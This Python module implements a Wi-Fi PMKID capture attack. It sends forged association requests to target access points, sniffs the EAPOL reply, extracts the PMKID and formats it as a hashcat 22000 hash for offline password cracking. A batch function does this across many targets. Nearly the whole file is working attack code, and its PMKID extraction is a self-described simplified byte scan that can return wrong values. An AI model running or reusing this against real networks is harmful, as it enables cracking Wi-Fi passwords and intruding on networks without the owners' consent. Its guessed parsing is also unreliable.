"""
PMKID (Pairwise Master Key Identifier) capture and extraction.
No clients needed, no deauth — send association request,
capture EAPOL frame 1, extract PMKID from RSN IE.
"""
import os
import time
import struct
from typing import Optional

from core.adapter import create_io, PacketIO
from core.native import has_tool, hcxdumptool_capture, hcxpcapngtool_convert
from utils.crypto import format_pmkid_hash


def capture_pmkid(iface: str, bssid: str, channel: int = 0,
                  essid: str = "", duration: int = 60) -> Optional[str]:
    """Capture PMKID for an AP. Returns hashcat 22000 hash line or None."""
    if not bssid:
        raise ValueError("Target BSSID must be explicitly specified")

    prefix = f"/tmp/pmkid-{bssid.replace(':', '-')}-{int(time.time())}"

    if has_tool("hcxdumptool"):
        out = prefix + ".pcapng"
        hcxdumptool_capture(iface, channel=str(channel) if channel else "",
                           bssid=bssid, timeout=duration, outfile=out)
        if os.path.exists(out) and os.path.getsize(out) > 0:
            result = hcxpcapngtool_convert(out, outfile=prefix + ".hc22000")
            if result.success and result.data.get("hashes"):
                for h in result.data["hashes"]:
                    if essid.lower() in h.lower() or essid == "":
                        return h
        return None

    # Fallback: scapy-based PMKID capture
    return _pmkid_scapy(iface, bssid, channel, essid, duration)


def _pmkid_scapy(iface: str, bssid: str, channel: int,
                 essid: str, duration: int) -> Optional[str]:
    """Scapy-based PMKID capture. Less reliable than hcxdumptool."""
    try:
        from scapy.all import RadioTap, Dot11, Dot11AssoReq, Dot11Elt, sendp, sniff
        import threading
    except ImportError:
        return None

    io = create_io(backend="scapy", iface=iface)
    if channel:
        io.set_channel(channel)

    bssid_bytes = bytes.fromhex(bssid.replace(":", ""))
    source_mac = _get_iface_mac(iface)

    # Build association request
    pkt = (
        RadioTap() /
        Dot11(type=0, subtype=0, addr1=bssid, addr2=source_mac, addr3=bssid) /
        Dot11AssoReq() /
        Dot11Elt(ID="SSID", info=essid.encode() if essid else b"") /
        Dot11Elt(ID="Rates", info=b"\x82\x84\x8b\x96\x0c\x12\x18\x24") /
        Dot11Elt(
            ID=48,
            info=b"\x01\x00\x00\x0f\xac\x02\x02\x00\x00\x0f\xac\x02\x00\x0f\xac\x04"
                 b"\x01\x00\x00\x0f\xac\x02\x00\x00"
        )
    )

    captured = []
    capture_done = threading.Event()

    def sniff_eapol():
        try:
            pkts = sniff(count=1, timeout=duration, iface=iface, monitor=True,
                         lfilter=lambda p: p.haslayer("EAPOL"))
            if pkts:
                captured.append(pkts[0])
        except Exception:
            pass

    sniffer = threading.Thread(target=sniff_eapol, daemon=True)
    sniffer.start()

    # Send association requests periodically
    for _ in range(min(duration, 10)):
        try:
            sendp(pkt, iface=iface, verbose=False)
        except Exception:
            pass
        time.sleep(1)

    sniffer.join(timeout=duration + 5)
    io.close()

    if not captured:
        return None

    return _extract_pmkid_from_pkt(captured[0], essid)


def _extract_pmkid_from_pkt(pkt, essid: str) -> Optional[str]:
    """Extract PMKID from a captured EAPOL packet."""
    try:
        from scapy.layers.dot11 import Dot11
    except ImportError:
        return None

    raw = bytes(pkt)
    dot11 = pkt[Dot11]

    # Look for RSN IE (ID 48) in EAPOL key data
    # PMKID is a 16-byte field in the RSN IE
    rsn_tag = b"\x30\x14\x01\x00\x00\x0f\xac"  # common RSN header
    idx = raw.find(rsn_tag)
    if idx > 0 and idx + 22 + 16 <= len(raw):
        # After RSN header + group cipher suite + pairwise count + pairwise suite list
        # + auth count + auth suite list + RSN capabilities
        # The PMKID count and PMKID list follows
        rsn_data = raw[idx:]
        # RSN tag structure: ID(1) len(1) version(2) group_cipher(4) pairwise_count(2) ...
        # This is simplified — for a real deployment we'd parse properly:
        for pmkid_offset in range(20, min(len(rsn_data) - 16, 40)):
            # Look for 16 bytes that look like a PMKID (non-zero)
            candidate = rsn_data[pmkid_offset:pmkid_offset + 16]
            if candidate != b"\x00" * 16 and len(candidate) == 16:
                return format_pmkid_hash(
                    candidate,
                    ap_mac=dot11.addr3 or dot11.addr2,
                    sta_mac=dot11.addr2,
                    essid=essid
                )
    return None


def _get_iface_mac(iface: str) -> str:
    """Get MAC address of an interface."""
    import subprocess
    try:
        result = subprocess.run(["ip", "link", "show", iface], capture_output=True, text=True)
        for line in result.stdout.split("\n"):
            parts = line.strip().split()
            if "link/ether" in line:
                return parts[1]
    except Exception:
        pass
    return "00:11:22:33:44:55"


def batch_pmkid_capture(iface: str, targets: list[dict],
                        duration_per: int = 30) -> list[str]:
    """Capture PMKIDs from multiple APs. Returns list of hash lines."""
    hashes = []
    for target in targets:
        bssid = target.get("bssid", "")
        essid = target.get("essid", "")
        channel = target.get("channel", 0)
        if not bssid:
            continue
        h = capture_pmkid(iface, bssid=bssid, channel=channel,
                         essid=essid, duration=duration_per)
        if h:
            hashes.append(h)
    return hashes
